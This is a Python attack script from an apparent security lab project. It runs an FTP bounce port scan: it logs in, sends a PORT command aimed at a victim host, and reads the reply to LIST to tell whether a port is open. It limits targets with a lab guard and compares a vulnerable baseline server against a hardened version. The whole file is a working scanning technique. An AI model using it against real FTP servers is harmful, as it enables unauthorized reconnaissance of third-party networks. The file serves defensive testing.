"""E3: FTP bounce / PORT abuse port-scan oracle (spec section 6).

Logs in, sends PORT pointing at the victim, then LIST. A 150/125
first reply means the server connected to the victim (open port);
v2 rejects the PORT with 501 and LIST then gets 425.

Usage:
    python attacks/e3_bounce/bounce.py --host 172.28.0.10 --port 2121 \
        --user alice --password lab-secret-1 \
        --victim-host 172.28.0.30 --victim-ports 9999,9998 \
        --out results/e3_bounce.json --label baseline
    # --victim-port N may be repeated instead of --victim-ports.
"""

from __future__ import annotations

import argparse
import json
import os
import re
import sys
import time

sys.path.insert(0, os.path.join(os.path.dirname(__file__), "..", ".."))

from attacks.lab_guard import assert_in_lab  # noqa: E402
from client.commands import FTPClient  # noqa: E402
from client.connection import FTPError  # noqa: E402


def _parse_ports(csv_text, repeated) -> list[int]:
    ports: list[int] = []
    if csv_text:
        for chunk in str(csv_text).split(","):
            chunk = chunk.strip()
            if chunk:
                ports.append(int(chunk))
    for p in repeated or []:
        ports.append(int(p))
    if not ports:
        ports = [9999, 9998]
    seen = []
    for p in ports:
        if p not in seen:
            seen.append(p)
    return seen


def _login_with_backoff(client, user: str, password: str, max_tries: int = 4) -> None:
    """Retry login when v2 I2 has temporarily locked this (IP, account).

    E2 immediately before E3 in the lab leaves alice locked for a few
    seconds; waiting out the advertised retry interval isolates the
    I1 PORT restriction E3 is meant to demonstrate.
    """
    for attempt in range(1, max_tries + 1):
        try:
            client.login(user, password)
            return
        except FTPError as e:
            if e.code != 421 or attempt == max_tries:
                raise
            raw = (e.reply.raw if e.reply is not None else "") or str(e)
            m = re.search(r"retry in (\d+(?:\.\d+)?)s", raw)
            wait = float(m.group(1)) if m else 2.0
            wait = max(0.2, min(wait, 10.0)) + 0.25
            print(f"login throttled (421); waiting {wait:.2f}s before retry", flush=True)
            time.sleep(wait)


def main(argv=None) -> int:
    ap = argparse.ArgumentParser(description="E3 FTP bounce")
    ap.add_argument("--host", default="172.28.0.10")
    ap.add_argument("--port", type=int, default=2121)
    ap.add_argument("--user", default="alice")
    ap.add_argument("--password", default="lab-secret-1")
    ap.add_argument("--victim-host", default="172.28.0.30")
    ap.add_argument("--victim-ports", default=None, help="comma-separated ports, e.g. 9999,9998")
    ap.add_argument("--victim-port", action="append", default=None, help="single port (repeatable)")
    ap.add_argument("--out", default="results/e3_bounce.json")
    ap.add_argument("--label", default="baseline")
    ap.add_argument("--timeout", type=float, default=5.0)
    args = ap.parse_args(argv)

    assert_in_lab(args.host)
    assert_in_lab(args.victim_host)
    ports = _parse_ports(args.victim_ports, args.victim_port)

    octets = args.victim_host.split(".")
    entries = []
    for port in ports:
        entry = {
            "port": port,
            "port_reply": None, "port_reply_code": None,
            "list_reply": None, "list_reply_code": None,
            "list_final": None, "list_final_code": None,
            "oracle_open": False, "port_open": False,
            "login_error": None, "login_error_code": None,
        }
        client = FTPClient(args.host, args.port, timeout=args.timeout)
        logged_in = False
        try:
            client.connect()
            _login_with_backoff(client, args.user, args.password)
            logged_in = True
            if len(octets) != 4:
                raise FTPError(f"victim host must be an IPv4 address: {args.victim_host}")
            port_arg = f"{','.join(octets)},{port // 256},{port % 256}"
            pr = client.raw_command(f"PORT {port_arg}")
            entry["port_reply"] = pr.raw
            entry["port_reply_code"] = pr.code
            lr = client.raw_command("LIST")
            entry["list_reply"] = lr.raw
            entry["list_reply_code"] = lr.code
            oracle = lr.code in (125, 150)
            entry["oracle_open"] = oracle
            entry["port_open"] = oracle
            if oracle:
                try:
                    fr = client.conn.read_reply(timeout=2.0)
                    entry["list_final"] = fr.raw
                    entry["list_final_code"] = fr.code
                except Exception as e:
                    entry["list_final"] = f"ERROR: {e}"
                    entry["list_final_code"] = getattr(e, "code", None)
        except FTPError as e:
            msg = e.reply.raw if e.reply is not None else str(e)
            if not logged_in:
                entry["login_error"] = msg
                entry["login_error_code"] = e.code
            elif entry["port_reply"] is None:
                entry["port_reply"] = msg
                entry["port_reply_code"] = e.code
            elif entry["list_reply"] is None:
                entry["list_reply"] = msg
                entry["list_reply_code"] = e.code
        except Exception as e:
            msg = f"ERROR: {type(e).__name__}: {e}"
            if not logged_in:
                entry["login_error"] = msg
            elif entry["port_reply"] is None:
                entry["port_reply"] = msg
            elif entry["list_reply"] is None:
                entry["list_reply"] = msg
        finally:
            try:
                client.quit()
            except Exception:
                pass
            try:
                client.close()
            except Exception:
                pass
        entries.append(entry)
        print(
            f"port {port}: PORT={entry['port_reply']} LIST={entry['list_reply']} "
            f"final={entry['list_final']} oracle_open={entry['oracle_open']}",
            flush=True,
        )

    summary = {
        "label": args.label,
        "ftp_host": args.host,
        "victim_host": args.victim_host,
        "ports": entries,
        "bounce_success": any(e["oracle_open"] for e in entries),
        "success_by_port": {str(e["port"]): e["oracle_open"] for e in entries},
    }
    try:
        parent = os.path.dirname(os.path.abspath(args.out))
        os.makedirs(parent, exist_ok=True)
        with open(args.out, "w", encoding="utf-8") as f:
            json.dump(summary, f, indent=2)
            f.write("\n")
    except OSError as e:
        print(f"ERROR: {e}", file=sys.stderr)
        return 2
    print(
        f"bounce_success={summary['bounce_success']} "
        f"success_by_port={summary['success_by_port']} out={args.out}",
        flush=True,
    )
    return 0


if __name__ == "__main__":
    sys.exit(main())
